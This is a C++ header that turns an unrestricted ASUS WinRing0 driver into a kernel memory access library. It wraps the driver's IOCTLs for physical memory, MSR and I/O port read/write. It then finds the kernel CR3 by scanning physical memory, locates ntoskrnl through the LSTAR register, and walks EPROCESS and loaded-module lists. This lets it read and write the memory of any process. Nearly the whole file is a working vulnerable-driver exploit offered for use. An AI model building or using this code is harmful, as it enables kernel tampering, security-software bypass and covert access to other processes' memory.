#pragma once
#define _CRT_SECURE_NO_WARNINGS
#include <Windows.h>
#include <stdio.h>
#include <cstdint>
#include <memory>
#include <string>
#include <vector>

#define ASUS_WINRING0_DEVICE L"\\\\.\\WinRing0_1_2_0"

// IOCTLs — standard WinRing0 1.2.0 (ASUS AsusNBRing0 fork, unrestricted)
#define IOCTL_OLS_GET_DRIVER_VERSION    0x9C402000
#define IOCTL_OLS_GET_REFCOUNT          0x9C402004
#define IOCTL_OLS_READ_MSR              0x9C402084
#define IOCTL_OLS_WRITE_MSR             0x9C402088
#define IOCTL_OLS_READ_PMC              0x9C40208C
#define IOCTL_OLS_HALT                  0x9C402090
#define IOCTL_OLS_READ_IO_PORT_BYTE     0x9C4060CC
#define IOCTL_OLS_READ_IO_PORT_WORD     0x9C4060D0
#define IOCTL_OLS_READ_IO_PORT_DWORD    0x9C4060D4
#define IOCTL_OLS_WRITE_IO_PORT_BYTE    0x9C40A0D8
#define IOCTL_OLS_WRITE_IO_PORT_WORD    0x9C40A0DC
#define IOCTL_OLS_WRITE_IO_PORT_DWORD   0x9C40A0E0
#define IOCTL_OLS_READ_MEMORY           0x9C406104
#define IOCTL_OLS_WRITE_MEMORY          0x9C40A108

#pragma pack(push, 1)
struct OLS_READ_MEMORY_INPUT {
    uint64_t PhysicalAddress;
    DWORD    UnitSize;
    DWORD    Count;
};

struct OLS_WRITE_MEMORY_INPUT {
    uint64_t PhysicalAddress;
    DWORD    UnitSize;
    DWORD    Count;
};

struct OLS_MSR {
    DWORD    Register;
    uint64_t Value;
};

struct OLS_IO_PORT {
    DWORD Port;
    DWORD Value;
};
#pragma pack(pop)

struct ProcessInfo {
    uint64_t eprocess = 0;
    uint64_t cr3 = 0;
    uint64_t pid = 0;
    char     name[16] = {};
};

struct ModuleInfo {
    uint64_t base = 0;
    uint32_t size = 0;
    char     name[256] = {};
};

class CAsusWinRing0 {
private:
    HANDLE m_hDevice = INVALID_HANDLE_VALUE;

    // cached kernel state — resolved once, reused everywhere
    uint64_t m_kernelCR3 = 0;
    uint64_t m_ntBase = 0;
    uint64_t m_systemEprocess = 0;

    struct {
        uint32_t DirectoryTableBase = 0x28;
        uint32_t UniqueProcessId = 0;
        uint32_t ActiveProcessLinks = 0;
        uint32_t ImageFileName = 0;
        bool valid = false;
    } m_offsets;

    bool Ioctl(DWORD code, PVOID inBuf, DWORD inSize, PVOID outBuf, DWORD outSize, DWORD* returned = nullptr) {
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(m_hDevice, code, inBuf, inSize, outBuf, outSize, &ret, nullptr);
        if (returned) *returned = ret;
        return ok != FALSE;
    }

    bool ResolveOffsets() {
        if (m_offsets.valid) return true;
        if (!m_systemEprocess) return false;

        BYTE data[0x800] = {};
        if (!ReadVirtual(m_kernelCR3, m_systemEprocess, data, sizeof(data))) return false;

        for (uint32_t off = 0x200; off < 0x600; off += 8) {
            if (*reinterpret_cast<uint64_t*>(data + off) != 4) continue;

            uint64_t flink = *reinterpret_cast<uint64_t*>(data + off + 8);
            if (flink < 0xFFFF000000000000ull) continue;

            m_offsets.UniqueProcessId = off;
            m_offsets.ActiveProcessLinks = off + 8;

            for (uint32_t nameOff = off + 0x100; nameOff < off + 0x200 && nameOff + 16 <= sizeof(data); nameOff += 8) {
                if (memcmp(data + nameOff, "System\0", 7) == 0) {
                    m_offsets.ImageFileName = nameOff;
                    m_offsets.valid = true;
                    return true;
                }
            }
        }
        return false;
    }

public:
    CAsusWinRing0() = default;
    ~CAsusWinRing0() { Close(); }

    CAsusWinRing0(const CAsusWinRing0&) = delete;
    CAsusWinRing0& operator=(const CAsusWinRing0&) = delete;

    bool Open() {
        m_hDevice = CreateFileW(ASUS_WINRING0_DEVICE, GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        return m_hDevice != INVALID_HANDLE_VALUE;
    }

    void Close() {
        if (m_hDevice != INVALID_HANDLE_VALUE) {
            CloseHandle(m_hDevice);
            m_hDevice = INVALID_HANDLE_VALUE;
        }
    }

    bool IsOpen() const { return m_hDevice != INVALID_HANDLE_VALUE; }
    uint64_t GetKernelCR3() const { return m_kernelCR3; }
    uint64_t GetNtBase() const { return m_ntBase; }

    // =========================== physical R/W ===========================

    bool ReadPhysical(uint64_t physAddr, PVOID buffer, DWORD size) {
        OLS_READ_MEMORY_INPUT input = { physAddr, 1, size };
        return Ioctl(IOCTL_OLS_READ_MEMORY, &input, sizeof(input), buffer, size);
    }

    bool WritePhysical(uint64_t physAddr, PVOID buffer, DWORD size) {
        DWORD totalSize = sizeof(OLS_WRITE_MEMORY_INPUT) + size;
        auto buf = std::make_unique<BYTE[]>(totalSize);
        auto* hdr = reinterpret_cast<OLS_WRITE_MEMORY_INPUT*>(buf.get());
        hdr->PhysicalAddress = physAddr;
        hdr->UnitSize = 1;
        hdr->Count = size;
        memcpy(buf.get() + sizeof(OLS_WRITE_MEMORY_INPUT), buffer, size);
        return Ioctl(IOCTL_OLS_WRITE_MEMORY, buf.get(), totalSize, nullptr, 0);
    }

    // =========================== page table walk ===========================

    uint64_t VirtToPhys(uint64_t cr3, uint64_t va) {
        if (!cr3) return 0;
        uint64_t pml4e = 0;
        if (!ReadPhysical((cr3 & ~0xFFFull) + ((va >> 39) & 0x1FF) * 8, &pml4e, 8) || !(pml4e & 1)) return 0;

        uint64_t pdpte = 0;
        if (!ReadPhysical((pml4e & ~0xFFFull) + ((va >> 30) & 0x1FF) * 8, &pdpte, 8) || !(pdpte & 1)) return 0;
        if (pdpte & 0x80) return (pdpte & 0xFFFFFFC0000000ull) + (va & 0x3FFFFFFF);

        uint64_t pde = 0;
        if (!ReadPhysical((pdpte & ~0xFFFull) + ((va >> 21) & 0x1FF) * 8, &pde, 8) || !(pde & 1)) return 0;
        if (pde & 0x80) return (pde & 0xFFFFFFFE00000ull) + (va & 0x1FFFFF);

        uint64_t pte = 0;
        if (!ReadPhysical((pde & ~0xFFFull) + ((va >> 12) & 0x1FF) * 8, &pte, 8) || !(pte & 1)) return 0;
        return (pte & ~0xFFFull) + (va & 0xFFF);
    }

    // =========================== virtual R/W ===========================

    bool ReadVirtual(uint64_t cr3, uint64_t va, PVOID buffer, SIZE_T size) {
        if (!cr3 || !buffer || size == 0) return false;
        SIZE_T done = 0;
        while (done < size) {
            uint64_t cur = va + done;
            uint64_t pa = VirtToPhys(cr3, cur);
            if (!pa) return false;
            SIZE_T chunk = min(size - done, (SIZE_T)(0x1000 - (cur & 0xFFF)));
            if (!ReadPhysical(pa, (BYTE*)buffer + done, (DWORD)chunk)) return false;
            done += chunk;
        }
        return true;
    }

    bool WriteVirtual(uint64_t cr3, uint64_t va, PVOID buffer, SIZE_T size) {
        if (!cr3 || !buffer || size == 0) return false;
        SIZE_T done = 0;
        while (done < size) {
            uint64_t cur = va + done;
            uint64_t pa = VirtToPhys(cr3, cur);
            if (!pa) return false;
            SIZE_T chunk = min(size - done, (SIZE_T)(0x1000 - (cur & 0xFFF)));
            if (!WritePhysical(pa, (BYTE*)buffer + done, (DWORD)chunk)) return false;
            done += chunk;
        }
        return true;
    }

    // convenience templates
    template<typename T> bool Read(uint64_t cr3, uint64_t va, T& out) { return ReadVirtual(cr3, va, &out, sizeof(T)); }
    template<typename T> bool Write(uint64_t cr3, uint64_t va, T& val) { return WriteVirtual(cr3, va, &val, sizeof(T)); }

    // =========================== MSR ===========================

    bool ReadMSR(DWORD reg, uint64_t& value) {
        OLS_MSR buf = { reg, 0 };
        if (!Ioctl(IOCTL_OLS_READ_MSR, &buf, sizeof(buf), &buf, sizeof(buf))) return false;
        value = buf.Value;
        return true;
    }

    bool WriteMSR(DWORD reg, uint64_t value) {
        OLS_MSR buf = { reg, value };
        return Ioctl(IOCTL_OLS_WRITE_MSR, &buf, sizeof(buf), nullptr, 0);
    }

    // =========================== IO ports ===========================

    bool ReadPortByte(WORD port, BYTE& v)  { OLS_IO_PORT b={port,0}; if(!Ioctl(IOCTL_OLS_READ_IO_PORT_BYTE,&b,8,&b,8))return false; v=(BYTE)b.Value; return true; }
    bool ReadPortDword(WORD port, DWORD& v){ OLS_IO_PORT b={port,0}; if(!Ioctl(IOCTL_OLS_READ_IO_PORT_DWORD,&b,8,&b,8))return false; v=b.Value; return true; }
    bool WritePortByte(WORD port, BYTE v)  { OLS_IO_PORT b={port,v}; return Ioctl(IOCTL_OLS_WRITE_IO_PORT_BYTE,&b,8,nullptr,0); }
    bool WritePortDword(WORD port, DWORD v){ OLS_IO_PORT b={port,v}; return Ioctl(IOCTL_OLS_WRITE_IO_PORT_DWORD,&b,8,nullptr,0); }

    // =========================== kernel init ===========================

    bool InitKernel() {
        // step 1: find CR3
        printf("[*] Scanning for kernel CR3...\n");
        BYTE page[0x1000];
        for (uint64_t phys = 0x100000; phys < 0x20000000; phys += 0x1000) {
            if (!ReadPhysical(phys, page, 0x1000)) continue;
            auto* pml4 = reinterpret_cast<uint64_t*>(page);
            int valid = 0; bool hasKernel = false;
            for (int i = 0; i < 512; i++) {
                if (!(pml4[i] & 1)) continue;
                uint64_t pfn = pml4[i] & ~0xFFFull;
                if (pfn == 0 || pfn > 0x800000000ull) continue;
                valid++;
                if (i >= 256) hasKernel = true;
            }
            if (valid >= 4 && hasKernel) {
                uint64_t test = VirtToPhys(phys, 0xFFFFF78000000000ull);
                if (test != 0) { m_kernelCR3 = phys; break; }
            }
        }
        if (!m_kernelCR3) { printf("[!] CR3 scan failed\n"); return false; }
        printf("[+] Kernel CR3: 0x%llX\n", m_kernelCR3);

        // step 2: find ntoskrnl via LSTAR
        uint64_t lstar = 0;
        if (!ReadMSR(0xC0000082, lstar) || !lstar) { printf("[!] LSTAR read failed\n"); return false; }
        for (uint64_t a = lstar & ~0xFFFull; a > (lstar & ~0xFFFull) - 0x2000000; a -= 0x1000) {
            BYTE mz[2] = {};
            if (ReadVirtual(m_kernelCR3, a, mz, 2) && mz[0] == 'M' && mz[1] == 'Z') { m_ntBase = a; break; }
        }
        if (!m_ntBase) { printf("[!] ntoskrnl base not found\n"); return false; }
        printf("[+] ntoskrnl: 0x%llX\n", m_ntBase);

        // step 3: resolve PsInitialSystemProcess → System EPROCESS
        uint64_t pPsInit = FindExport(m_ntBase, "PsInitialSystemProcess");
        if (!pPsInit || !Read(m_kernelCR3, pPsInit, m_systemEprocess) || !m_systemEprocess) {
            printf("[!] PsInitialSystemProcess failed\n"); return false;
        }
        printf("[+] System EPROCESS: 0x%llX\n", m_systemEprocess);

        // step 4: auto-detect EPROCESS offsets
        if (!ResolveOffsets()) { printf("[!] EPROCESS offset detection failed\n"); return false; }
        printf("[+] Offsets: PID=0x%X Links=0x%X Name=0x%X\n",
            m_offsets.UniqueProcessId, m_offsets.ActiveProcessLinks, m_offsets.ImageFileName);

        // step 5: show Windows version
        DWORD maj = 0, min = 0, bld = 0;
        Read(m_kernelCR3, 0xFFFFF78000000000ull + 0x26C, maj);
        Read(m_kernelCR3, 0xFFFFF78000000000ull + 0x270, min);
        Read(m_kernelCR3, 0xFFFFF78000000000ull + 0x260, bld);
        printf("[+] Windows %d.%d Build %d\n", maj, min, bld);

        return true;
    }

    // =========================== PE exports ===========================

    uint64_t FindExport(uint64_t moduleBase, const char* name) {
        if (!m_kernelCR3 || !moduleBase) return 0;
        DWORD peOff = 0;
        if (!Read(m_kernelCR3, moduleBase + 0x3C, peOff)) return 0;

        DWORD exportRVA = 0;
        if (!Read(m_kernelCR3, moduleBase + peOff + 0x88, exportRVA) || !exportRVA) return 0;

        DWORD numNames = 0, addrFuncs = 0, addrNames = 0, addrOrds = 0;
        Read(m_kernelCR3, moduleBase + exportRVA + 0x18, numNames);
        Read(m_kernelCR3, moduleBase + exportRVA + 0x1C, addrFuncs);
        Read(m_kernelCR3, moduleBase + exportRVA + 0x20, addrNames);
        Read(m_kernelCR3, moduleBase + exportRVA + 0x24, addrOrds);

        size_t nameLen = strlen(name);
        for (DWORD i = 0; i < numNames; i++) {
            DWORD nameRVA = 0;
            if (!Read(m_kernelCR3, moduleBase + addrNames + i * 4, nameRVA)) continue;
            char buf[128] = {};
            ReadVirtual(m_kernelCR3, moduleBase + nameRVA, buf, min(nameLen + 1, (size_t)127));
            if (strcmp(buf, name) == 0) {
                WORD ord = 0;
                Read(m_kernelCR3, moduleBase + addrOrds + i * 2, ord);
                DWORD funcRVA = 0;
                Read(m_kernelCR3, moduleBase + addrFuncs + ord * 4, funcRVA);
                return moduleBase + funcRVA;
            }
        }
        return 0;
    }

    // =========================== kernel modules ===========================

    uint64_t FindModule(const char* moduleName, uint32_t* outSize = nullptr) {
        uint64_t pList = FindExport(m_ntBase, "PsLoadedModuleList");
        if (!pList) return 0;

        uint64_t flink = 0;
        Read(m_kernelCR3, pList, flink);

        for (int i = 0; i < 512; i++) {
            if (!flink || flink == pList) break;

            USHORT nameLen = 0; uint64_t nameBuf = 0;
            Read(m_kernelCR3, flink + 0x58, nameLen);
            Read(m_kernelCR3, flink + 0x60, nameBuf);

            if (nameLen > 0 && nameLen < 512 && nameBuf > 0xFFFF000000000000ull) {
                wchar_t wname[256] = {};
                ReadVirtual(m_kernelCR3, nameBuf, wname, min((int)nameLen, 510));
                char narrow[256] = {};
                for (int j = 0; j < 255 && wname[j]; j++) narrow[j] = (char)wname[j];

                if (_stricmp(narrow, moduleName) == 0) {
                    uint64_t base = 0; uint32_t size = 0;
                    Read(m_kernelCR3, flink + 0x30, base);
                    Read(m_kernelCR3, flink + 0x40, size);
                    if (outSize) *outSize = size;
                    return base;
                }
            }
            Read(m_kernelCR3, flink, flink);
        }
        return 0;
    }

    bool EnumerateModules(std::vector<ModuleInfo>& outList) {
        uint64_t pList = FindExport(m_ntBase, "PsLoadedModuleList");
        if (!pList) return false;

        uint64_t flink = 0;
        Read(m_kernelCR3, pList, flink);

        for (int i = 0; i < 512; i++) {
            if (!flink || flink == pList) break;

            ModuleInfo mod = {};
            Read(m_kernelCR3, flink + 0x30, mod.base);
            Read(m_kernelCR3, flink + 0x40, mod.size);

            USHORT nameLen = 0; uint64_t nameBuf = 0;
            Read(m_kernelCR3, flink + 0x58, nameLen);
            Read(m_kernelCR3, flink + 0x60, nameBuf);
            if (nameLen > 0 && nameBuf > 0xFFFF000000000000ull) {
                wchar_t wname[256] = {};
                ReadVirtual(m_kernelCR3, nameBuf, wname, min((int)nameLen, 510));
                for (int j = 0; j < 255 && wname[j]; j++) mod.name[j] = (char)wname[j];
            }

            outList.push_back(mod);
            Read(m_kernelCR3, flink, flink);
        }
        return true;
    }

    // =========================== process targeting ===========================

    bool FindProcess(const char* name, ProcessInfo& out) {
        if (!m_offsets.valid) return false;

        uint64_t listHead = m_systemEprocess + m_offsets.ActiveProcessLinks;
        uint64_t cur = 0;
        Read(m_kernelCR3, listHead, cur);

        for (int i = 0; i < 4096 && cur && cur != listHead; i++) {
            uint64_t eproc = cur - m_offsets.ActiveProcessLinks;
            char img[16] = {};
            ReadVirtual(m_kernelCR3, eproc + m_offsets.ImageFileName, img, 15);

            if (_stricmp(img, name) == 0) {
                out.eprocess = eproc;
                Read(m_kernelCR3, eproc + m_offsets.UniqueProcessId, out.pid);
                Read(m_kernelCR3, eproc + m_offsets.DirectoryTableBase, out.cr3);
                memcpy(out.name, img, 16);
                return true;
            }
            Read(m_kernelCR3, cur, cur);
        }
        return false;
    }

    bool EnumerateProcesses(std::vector<ProcessInfo>& outList) {
        if (!m_offsets.valid) return false;

        // system process
        ProcessInfo sys = {};
        sys.eprocess = m_systemEprocess;
        sys.pid = 4;
        Read(m_kernelCR3, m_systemEprocess + m_offsets.DirectoryTableBase, sys.cr3);
        memcpy(sys.name, "System", 7);
        outList.push_back(sys);

        uint64_t listHead = m_systemEprocess + m_offsets.ActiveProcessLinks;
        uint64_t cur = 0;
        Read(m_kernelCR3, listHead, cur);

        for (int i = 0; i < 4096 && cur && cur != listHead; i++) {
            ProcessInfo p = {};
            p.eprocess = cur - m_offsets.ActiveProcessLinks;
            Read(m_kernelCR3, p.eprocess + m_offsets.UniqueProcessId, p.pid);
            Read(m_kernelCR3, p.eprocess + m_offsets.DirectoryTableBase, p.cr3);
            ReadVirtual(m_kernelCR3, p.eprocess + m_offsets.ImageFileName, p.name, 15);
            outList.push_back(p);
            Read(m_kernelCR3, cur, cur);
        }
        return true;
    }

    uint64_t GetProcessBase(uint64_t eprocess, uint64_t cr3) {
        BYTE data[0x800] = {};
        if (!ReadVirtual(m_kernelCR3, eprocess, data, sizeof(data))) return 0;

        for (uint32_t off = 0x500; off < 0x600; off += 8) {
            uint64_t peb = *reinterpret_cast<uint64_t*>(data + off);
            if (peb < 0x10000 || peb > 0x7FFFFFFFFFFull) continue;
            uint64_t imageBase = 0;
            if (!Read(cr3, peb + 0x10, imageBase)) continue;
            BYTE mz[2] = {};
            if (ReadVirtual(cr3, imageBase, mz, 2) && mz[0] == 'M' && mz[1] == 'Z')
                return imageBase;
        }
        return 0;
    }
};
